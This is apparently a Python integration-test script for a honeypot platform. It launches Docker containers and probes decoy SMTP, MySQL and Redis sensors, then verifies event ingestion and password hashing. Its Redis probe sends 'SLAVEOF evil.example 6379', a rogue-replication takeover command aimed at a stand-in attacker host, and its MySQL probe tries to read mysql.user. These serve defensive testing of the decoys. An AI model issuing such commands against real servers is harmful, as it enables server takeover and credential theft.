"""K3 live probe for the SMTP, MySQL and Redis honeypot sensors.

Starts disposable PostgreSQL, Redis, a current-worktree Kraken API and a
current-worktree sensor runner with the ``enterprise-decoy`` profile. Probes
all three new protocols from the host on loopback-published ports, then checks
that the API ingested the events, captured the usernames/actions and stored no
plaintext password. Only resources labelled for this run are removed.

Run from ``services/kraken``:
    python scripts/k3_protocols_live_probe.py
"""
from __future__ import annotations

import asyncio
import json
import os
import secrets
import socket
import sys
import tempfile
import time
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

# Import the installed alembic package before ROOT is put on sys.path: the
# local ``alembic/`` migrations directory must not shadow it.
import alembic  # noqa: E402,F401
import alembic.command  # noqa: E402
import alembic.config  # noqa: E402

sys.path.insert(0, str(ROOT))

from honeypot import identity  # noqa: E402
from isolated_docker import (  # noqa: E402
    IsolatedEnv,
    cleanup_evidence,
    docker_available,
    free_port,
    image_exists,
    shared_containers,
)

if sys.platform == "win32":
    asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())

APP_IMAGE = "aegis-kraken:local"
PG_IMAGE = "postgres:16-alpine"
REDIS_IMAGE = "redis:7-alpine"


def _alembic_cfg():
    cfg = alembic.config.Config(str(ROOT / "alembic.ini"))
    cfg.set_main_option("script_location", str(ROOT / "alembic"))
    return cfg


def _docker_capture(args: list[str], timeout: int = 120):
    import subprocess

    return subprocess.run(args, text=True, capture_output=True, timeout=timeout)


async def _wait_http(url: str, timeout: float = 90.0) -> float:
    import httpx

    started = time.perf_counter()
    deadline = started + timeout
    last_error = None
    async with httpx.AsyncClient(timeout=2.0) as client:
        while time.perf_counter() < deadline:
            try:
                resp = await client.get(url)
                if resp.status_code < 500:
                    return time.perf_counter() - started
                last_error = f"HTTP {resp.status_code}"
            except Exception as exc:
                last_error = type(exc).__name__
            await asyncio.sleep(0.3)
    raise RuntimeError(f"API did not become ready: {last_error}")


def _port_open(port: int, host: str = "127.0.0.1", timeout: float = 0.5) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def _wait_ports(ports: list[int], timeout: float = 60.0, container: str = "", needles: list[str] | None = None) -> dict:
    """Wait for real listeners, not just Docker's published-port proxy.

    Docker's userland proxy accepts a host connection before the container
    process binds the port, so the log line emitted after each listener is up
    is the authoritative readiness signal.
    """
    started = time.perf_counter()
    deadline = started + timeout
    while time.perf_counter() < deadline:
        logs = ""
        if container:
            captured = _docker_capture(["docker", "logs", container], timeout=15)
            logs = captured.stdout + captured.stderr
        # Do not probe the host port here: each connection would create a real
        # sensor session event before the intended probe runs.
        if needles and all(needle in logs for needle in needles):
            return {"ready": True, "seconds": round(time.perf_counter() - started, 3)}
        time.sleep(0.3)
    return {
        "ready": False,
        "seconds": round(time.perf_counter() - started, 3),
        "open": [port for port in ports if _port_open(port)],
    }


def _read_exact(sock: socket.socket, length: int) -> bytes:
    chunks = []
    remaining = length
    while remaining:
        chunk = sock.recv(remaining)
        if not chunk:
            raise RuntimeError("connection closed")
        chunks.append(chunk)
        remaining -= len(chunk)
    return b"".join(chunks)


def _readline(sock: socket.socket) -> bytes:
    out = bytearray()
    while not out.endswith(b"\r\n"):
        chunk = sock.recv(1)
        if not chunk:
            break
        out.extend(chunk)
    return bytes(out)


def _probe_smtp(port: int) -> dict:
    import smtplib

    started = time.perf_counter()
    client = smtplib.SMTP("127.0.0.1", port, timeout=8)
    try:
        code, banner = client.ehlo("probe.local")
        assert code == 250 and "AUTH PLAIN LOGIN" in banner.decode("utf-8", "replace")
        code, _ = client.login("alice", "S3cret!")
        assert code == 235
        recipient = f"finance@{identity.DOMAIN}"
        refused = client.sendmail(
            "alice@example.test",
            [recipient],
            f"From: alice@example.test\r\nTo: {recipient}\r\n"
            "Subject: Invoice\r\n\r\nPlease review the payment.\r\n",
        )
        assert refused == {}
        code, _ = client.quit()
        assert code == 221
    finally:
        try:
            client.close()
        except Exception:
            pass
    return {"protocol": "smtp", "ok": True, "seconds": round(time.perf_counter() - started, 3)}


def _mysql_packet(sock: socket.socket) -> tuple[int, bytes]:
    header = _read_exact(sock, 4)
    length = int.from_bytes(header[:3], "little")
    return header[3], _read_exact(sock, length)


def _mysql_send(sock: socket.socket, seq: int, payload: bytes) -> None:
    sock.sendall(len(payload).to_bytes(3, "little") + bytes([seq]) + payload)


def _mysql_result(sock: socket.socket) -> list[bytes]:
    seq, first = _mysql_packet(sock)
    assert first[:1] != b"\xff", first
    columns = first[0]
    for _ in range(columns):
        _mysql_packet(sock)
    seq, eof = _mysql_packet(sock)
    assert eof[:1] == b"\xfe"
    rows = []
    while True:
        _, payload = _mysql_packet(sock)
        if payload[:1] == b"\xfe" and len(payload) < 9:
            return rows
        rows.append(payload)


def _probe_mysql(port: int) -> dict:
    started = time.perf_counter()
    sock = socket.create_connection(("127.0.0.1", port), timeout=8)
    try:
        seq, handshake = _mysql_packet(sock)
        assert seq == 0 and handshake[:1] == b"\x0a"
        caps = 0x00000200 | 0x00008000 | 0x00080000 | 0x00000008
        scramble = b"0123456789abcdefghij"
        response = (
            caps.to_bytes(4, "little")
            + (16777216).to_bytes(4, "little")
            + b"\x2d"
            + b"\x00" * 23
            + b"dbaudit\x00"
            + bytes([len(scramble)])
            + scramble
            + str(identity.current()["mysql"]["placeholder_db"]).encode() + b"\x00"
            + b"mysql_native_password\x00"
        )
        _mysql_send(sock, 1, response)
        seq, ok = _mysql_packet(sock)
        assert seq == 2 and ok[:1] == b"\x00"
        _mysql_send(sock, 0, b"\x03SELECT VERSION()")
        version_rows = _mysql_result(sock)
        mysql_estate = identity.current()["mysql"]
        assert version_rows and str(mysql_estate["version"]).encode() in version_rows[0]
        _mysql_send(sock, 0, b"\x03SHOW DATABASES")
        db_rows = _mysql_result(sock)
        assert any(str(mysql_estate["placeholder_db"]).encode() in row for row in db_rows)
        _mysql_send(sock, 0, b"\x03SELECT * FROM mysql.user")
        seq, err = _mysql_packet(sock)
        assert err[:1] == b"\xff" and int.from_bytes(err[1:3], "little") == 1142
        _mysql_send(sock, 0, b"\x03SELECT user(), current_user()")
        seq, err = _mysql_packet(sock)
        assert err[:1] == b"\xff"
        _mysql_send(sock, 0, b"\x01")
    finally:
        sock.close()
    return {"protocol": "mysql", "ok": True, "seconds": round(time.perf_counter() - started, 3)}


def _resp_encode(*parts: str) -> bytes:
    out = [f"*{len(parts)}\r\n".encode()]
    for part in parts:
        data = part.encode("utf-8")
        out.append(f"${len(data)}\r\n".encode() + data + b"\r\n")
    return b"".join(out)


def _resp_read(sock: socket.socket):
    line = _readline(sock)
    assert line, "empty RESP response"
    kind, body = line[:1], line[1:].strip()
    if kind == b"+":
        return body.decode("utf-8", "replace")
    if kind == b"-":
        return ("error", body.decode("utf-8", "replace"))
    if kind == b":":
        return int(body)
    if kind == b"$":
        length = int(body)
        if length < 0:
            return None
        data = _read_exact(sock, length + 2)
        return data[:-2].decode("utf-8", "replace")
    if kind == b"*":
        count = int(body)
        return [_resp_read(sock) for _ in range(count)]
    raise AssertionError(f"unexpected RESP {line!r}")


def _probe_redis(port: int) -> dict:
    started = time.perf_counter()
    sock = socket.create_connection(("127.0.0.1", port), timeout=8)
    try:
        sock.sendall(_resp_encode("PING"))
        first = _resp_read(sock)
        assert first[0] == "error" and "NOAUTH" in first[1], first
        sock.sendall(_resp_encode("AUTH", "default", str(identity.current()["redis"]["requirepass"])))
        assert _resp_read(sock) == "OK"
        sock.sendall(_resp_encode("SET", "probe:key", "probe-value", "EX", "60"))
        assert _resp_read(sock) == "OK"
        sock.sendall(_resp_encode("GET", "probe:key"))
        assert _resp_read(sock) == "probe-value"
        sock.sendall(_resp_encode("CONFIG", "GET", "dir"))
        config = _resp_read(sock)
        assert config == ["dir", "/var/lib/redis"], config
        sock.sendall(_resp_encode("SLAVEOF", "evil.example", "6379"))
        assert _resp_read(sock) == "OK"
        sock.sendall(_resp_encode("EVAL", "return 1", "0"))
        error = _resp_read(sock)
        assert error[0] == "error" and "unknown command" in error[1], error
        sock.sendall(_resp_encode("QUIT"))
        assert _resp_read(sock) == "OK"
    finally:
        sock.close()
    return {"protocol": "redis", "ok": True, "seconds": round(time.perf_counter() - started, 3)}


async def _main() -> tuple[dict, bool]:
    import asyncpg
    import httpx

    if not docker_available():
        raise RuntimeError("Docker daemon is not available")
    for image in (APP_IMAGE, PG_IMAGE, REDIS_IMAGE):
        if not image_exists(image):
            raise RuntimeError(f"local image not available: {image}")
    design_tokens = ROOT.parents[1] / "frontend" / "src" / "lib" / "design-tokens.json"
    if not design_tokens.is_file():
        raise RuntimeError(f"design tokens not found: {design_tokens}")

    token = secrets.token_hex(4)
    env_res = IsolatedEnv(prefix="kraken-proto", token=token)
    tmp_root = Path(tempfile.mkdtemp(prefix="kraken-proto-data-"))
    api_name = f"kraken-proto-{token}-api"
    sensor_name = f"kraken-proto-{token}-sensors"
    before_containers = shared_containers()
    evidence: dict = {
        "started_at": datetime.now(timezone.utc).isoformat(),
        "base_sha": None,
    }
    evidence["resources"] = {
        "network": env_res.network,
        "api": api_name,
        "sensors": sensor_name,
        "images": {"app": APP_IMAGE, "postgres": PG_IMAGE, "redis": REDIS_IMAGE},
    }
    env_res.create_network()
    probe_result: dict = {}
    ok = False
    error: str | None = None
    try:
        pg_name, pg_port = env_res.start_postgres(image=PG_IMAGE)
        redis_name, redis_port = env_res.start_redis(image=REDIS_IMAGE)
        env_res.containers.extend([api_name, sensor_name])

        internal_key = f"k3-proto-live-{secrets.token_hex(16)}"
        secret_key = f"k3-proto-live-{secrets.token_hex(24)}"
        db_host_url = f"postgresql+asyncpg://kraken:kraken_it_pass@127.0.0.1:{pg_port}/krakendb"
        os.environ.update({
            "DATABASE_URL": db_host_url,
            "REDIS_URL": f"redis://127.0.0.1:{redis_port}/0",
            "SECRET_KEY": secret_key,
            "INTERNAL_API_KEY": internal_key,
            "OBJECT_STORE_BACKEND": "local",
            "RETENTION_ENABLED": "false",
            "AEGIS_INGEST_ENABLED": "false",
        })
        await asyncio.to_thread(alembic.command.upgrade, _alembic_cfg(), "head")
        from app.core.security import hash_password

        conn = await asyncpg.connect(
            user="kraken", password="kraken_it_pass", host="127.0.0.1",
            port=pg_port, database="krakendb",
        )
        try:
            await conn.execute(
                "INSERT INTO users (username, hashed_password, is_active, is_admin, role, token_version) "
                "VALUES ('proto-admin', $1, true, true, 'admin', 0)",
                hash_password("ProtoAdmin123!"),
            )
        finally:
            await conn.close()

        db_internal = f"postgresql+asyncpg://kraken:kraken_it_pass@{pg_name}:5432/krakendb"
        redis_internal = f"redis://{redis_name}:6379/0"
        api_port = free_port()
        api_args = [
            "docker", "run", "-d", "--name", api_name, *env_res.label_args(),
            "--network", env_res.network,
            "-p", f"127.0.0.1:{api_port}:8000",
            "-v", f"{ROOT}:/app:ro",
            "-v", f"{design_tokens}:/tmp/design-tokens.json:ro",
            "WORKDIR", "/app",
            "-e", "DESIGN_TOKENS_PATH=/tmp/design-tokens.json",
            "-e", f"DATABASE_URL={db_internal}",
            "-e", f"REDIS_URL={redis_internal}",
            "-e", "DEBUG=true",
            "-e", f"SECRET_KEY={secret_key}",
            "-e", f"INTERNAL_API_KEY={internal_key}",
            "-e", "DATA_DIR=/tmp/kraken-data",
            "-e", "MALWARE_DIR=/tmp/kraken-data/malware",
            "-e", "LOGS_DIR=/tmp/kraken-data/logs",
            "-e", "SIEM_LOG_FILE=/tmp/kraken-data/logs/siem.jsonl",
            "-e", "FILE_ANALYSIS_STORAGE_DIR=/tmp/kraken-data/samples",
            "-e", "OBJECT_STORE_BACKEND=local",
            "-e", "FILE_ANALYSIS_ENABLED=false",
            "-e", "RETENTION_ENABLED=false",
            "-e", "AEGIS_INGEST_ENABLED=false",
            "-e", "RATE_LIMIT_INGEST=100000/minute",
            "-e", "RATE_LIMIT_DEFAULT=100000/minute",
            APP_IMAGE,
        ]
        # Docker `run` has no WORKDIR flag; remove the placeholder above.
        api_args = [arg for arg in api_args if arg != "WORKDIR" and arg != "/app"]
        api_run = _docker_capture(api_args, timeout=60)
        if api_run.returncode != 0:
            raise RuntimeError(f"API container did not start: {api_run.stderr[-600:]}")
        api_base = f"http://127.0.0.1:{api_port}"
        try:
            evidence["api_start_s"] = round(
                await _wait_http(f"{api_base}/api/v1/health", timeout=90), 3
            )
        except Exception:
            logs = _docker_capture(["docker", "logs", api_name], timeout=20)
            raise RuntimeError(
                f"API container not ready: {(logs.stdout + logs.stderr)[-1500:]}"
            )

        smtp_host_port = free_port()
        mysql_host_port = free_port()
        redis_host_port = free_port()
        sensor_args = [
            "docker", "run", "-d", "--name", sensor_name, *env_res.label_args(),
            "--network", env_res.network,
            "-p", f"127.0.0.1:{smtp_host_port}:2525",
            "-p", f"127.0.0.1:{mysql_host_port}:3306",
            "-p", f"127.0.0.1:{redis_host_port}:6379",
            "-v", f"{ROOT}:/app:ro",
            "-e", f"INTERNAL_API_KEY={internal_key}",
            "-e", f"SANDBOX_API_URL=http://{api_name}:8000/api/v1/containers",
            "-e", "SENSOR_PROFILE=enterprise-decoy",
            "-e", "SENSOR_BIND_HOST=0.0.0.0",
            "-e", "SENSOR_HEARTBEAT_INTERVAL_S=2",
            "-e", "DATA_DIR=/tmp/kraken-data",
            "-e", "MALWARE_DIR=/tmp/kraken-data/malware",
            "-e", "LOGS_DIR=/tmp/kraken-data/logs",
            "-e", "SIEM_LOG_FILE=/tmp/kraken-data/logs/siem.jsonl",
            "-e", "SENSOR_HEALTH_PORT=8091",
            "-w", "/app",
            APP_IMAGE,
            "sh", "-c", "exec python honeypot/runner.py",
        ]
        sensor_run = _docker_capture(sensor_args, timeout=60)
        if sensor_run.returncode != 0:
            raise RuntimeError(f"Sensor container did not start: {sensor_run.stderr[-800:]}")
        ready = _wait_ports(
            [smtp_host_port, mysql_host_port, redis_host_port],
            timeout=60,
            container=sensor_name,
            needles=[
                "[SMTP Sensor] Listening on",
                "[MySQL Sensor] Listening on",
                "[Redis Sensor] Listening on",
            ],
        )
        evidence["sensor_ports"] = ready
        if not ready.get("ready"):
            logs = _docker_capture(["docker", "logs", sensor_name], timeout=20)
            raise RuntimeError(
                f"Sensor listeners not ready: {ready} logs={(logs.stdout + logs.stderr)[-1500:]}"
            )

        for name, func, port in (
            ("smtp", _probe_smtp, smtp_host_port),
            ("mysql", _probe_mysql, mysql_host_port),
            ("redis", _probe_redis, redis_host_port),
        ):
            evidence["probe_stage"] = name
            try:
                probe_result[name] = await asyncio.to_thread(func, port)
            except Exception as exc:
                raise RuntimeError(f"probe {name} failed: {type(exc).__name__}: {exc}") from exc
            evidence["probes"] = probe_result

        expected = {"smtp", "mysql", "redis"}
        deadline = time.time() + 30
        rows: list[dict] = []
        while time.time() < deadline:
            conn = await asyncpg.connect(
                user="kraken", password="kraken_it_pass", host="127.0.0.1",
                port=pg_port, database="krakendb",
            )
            try:
                raw = await conn.fetch(
                    "SELECT e.id, e.session_id, e.attacker_ip, e.sensor_type, e.sensor_port, "
                    "(SELECT string_agg(c.command, E'\\n' ORDER BY c.id) FROM attack_commands c "
                    " WHERE c.event_id = e.id) AS commands, "
                    "(SELECT string_agg(ca.username, ' | ' ORDER BY ca.id) FROM credential_attempts ca "
                    " WHERE ca.event_id = e.id) AS usernames, "
                    "(SELECT coalesce(string_agg(coalesce(ca.password, ''), '' ORDER BY ca.id), '') "
                    " FROM credential_attempts ca WHERE ca.event_id = e.id) AS passwords, "
                    "(SELECT count(*) FROM credential_attempts ca WHERE ca.event_id = e.id) AS cred_count "
                    "FROM attack_events e WHERE e.sensor_type = ANY($1::text[]) ORDER BY e.id",
                    sorted(expected),
                )
                rows = [dict(r) for r in raw]
            finally:
                await conn.close()
            if all(
                any(row["sensor_type"] == sensor and row["usernames"] for row in rows)
                for sensor in expected
            ):
                break
            await asyncio.sleep(1)
        evidence["event_count"] = len(rows)
        evidence["event_sensors"] = sorted({row["sensor_type"] for row in rows})
        evidence["event_summaries"] = [
            {
                "sensor": row["sensor_type"],
                "sensor_port": row["sensor_port"],
                "usernames": row["usernames"],
                "commands_lines": len((row["commands"] or "").splitlines()),
                "password_hash_present": bool(row["passwords"]),
            }
            for row in rows
        ]
        assert expected <= set(evidence["event_sensors"]), evidence

        by_sensor = {
            row["sensor_type"]: row
            for row in rows
            if row["usernames"]
        }
        assert expected <= set(by_sensor), evidence
        assert by_sensor["smtp"]["usernames"] and "alice" in by_sensor["smtp"]["usernames"]
        assert "auth[simulated]" in (by_sensor["smtp"]["commands"] or "")
        assert "MAIL FROM" in (by_sensor["smtp"]["commands"] or "")
        assert "data_complete" in (by_sensor["smtp"]["commands"] or "")
        assert by_sensor["mysql"]["usernames"] and "dbaudit" in by_sensor["mysql"]["usernames"]
        assert "login_attempt" in (by_sensor["mysql"]["commands"] or "")
        assert "SELECT VERSION()" in (by_sensor["mysql"]["commands"] or "")
        assert "result_set" in (by_sensor["mysql"]["commands"] or "")
        assert by_sensor["redis"]["usernames"] and "default" in by_sensor["redis"]["usernames"]
        redis_cmds = by_sensor["redis"]["commands"] or ""
        assert "auth[simulated]" in redis_cmds
        assert "command=\"SET\"" in redis_cmds
        assert "replicaof_simulated" in redis_cmds
        assert "outbound=\"none\"" in redis_cmds
        assert "disabled_command" in redis_cmds
        serialized = json.dumps(rows)
        for secret in ("S3cret!", "R3dis-Secret!", "ProtoAdmin123!"):
            assert secret not in serialized, "plaintext credential leaked into stored events"
        assert by_sensor["smtp"]["passwords"].startswith("hmac-sha256:")
        assert by_sensor["redis"]["passwords"].startswith("hmac-sha256:")
        assert not by_sensor["mysql"]["passwords"]

        async with httpx.AsyncClient(base_url=api_base, timeout=15.0) as client_http:
            login = await client_http.post(
                "/api/v1/auth/login",
                json={"username": "proto-admin", "password": "ProtoAdmin123!"},
            )
            assert login.status_code == 200, login.text
            auth = {"Authorization": f"Bearer {login.json()['access_token']}"}
            for sensor in sorted(expected):
                listed = (
                    await client_http.get(
                        f"/api/v1/events/?sensor_type={sensor}&limit=20", headers=auth
                    )
                ).json()
                assert listed, f"no API events for {sensor}"
            telemetry = None
            nodes = []
            for _ in range(30):
                telemetry = (
                    await client_http.get("/api/v1/ops/sensors/telemetry", headers=auth)
                ).json()
                nodes = telemetry.get("nodes") or []
                matching = [
                    node for node in nodes if node.get("profile") == "enterprise-decoy"
                ]
                if matching and all(
                    next(
                        (
                            item.get("status")
                            for item in node.get("sensors", [])
                            if item.get("sensor") == sensor
                        ),
                        None,
                    ) == "listening"
                    for node in matching[:1]
                    for sensor in ("smtp", "mysql", "redis")
                ):
                    break
                await asyncio.sleep(1)
            evidence["telemetry_nodes"] = [
                {
                    "profile": node.get("profile"),
                    "enabled": node.get("enabled"),
                    "sensors": {
                        item["sensor"]: item["status"] for item in node.get("sensors", [])
                    },
                }
                for node in nodes
            ]
            assert any(
                node.get("profile") == "enterprise-decoy"
                and {"smtp", "mysql", "redis"} <= set(node.get("enabled") or [])
                and {
                    item.get("sensor"): item.get("status")
                    for item in node.get("sensors", [])
                    if item.get("sensor") in ("smtp", "mysql", "redis")
                }
                == {"smtp": "listening", "mysql": "listening", "redis": "listening"}
                for node in nodes
            ), telemetry
        ok = True
    except Exception as exc:
        error = f"{type(exc).__name__}: {exc}"
        evidence["error"] = error
        for name in (sensor_name, api_name):
            if name in env_res.containers:
                logs = _docker_capture(["docker", "logs", name], timeout=20)
                evidence.setdefault("debug_logs", {})[name] = (
                    logs.stdout + logs.stderr
                )[-2500:]
    finally:
        try:
            env_res.cleanup()
            leftovers = env_res.leftovers()
            after_containers = shared_containers()
            evidence.update(
                cleanup_evidence("kraken-proto", before_containers, after_containers, leftovers)
            )
            evidence["cleanup"]["own_images"] = []
        finally:
            import shutil

            shutil.rmtree(tmp_root, ignore_errors=True)
    evidence["finished_at"] = datetime.now(timezone.utc).isoformat()
    evidence["ok"] = ok
    return evidence, ok


def main() -> int:
    import argparse

    parser = argparse.ArgumentParser()
    parser.add_argument("--json-out", default="")
    args = parser.parse_args()
    evidence, ok = asyncio.run(_main())
    payload = json.dumps(evidence, indent=2)
    if args.json_out:
        Path(args.json_out).write_text(payload + "\n", encoding="utf-8")
    print(payload)
    return 0 if ok else 1


if __name__ == "__main__":
    raise SystemExit(main())
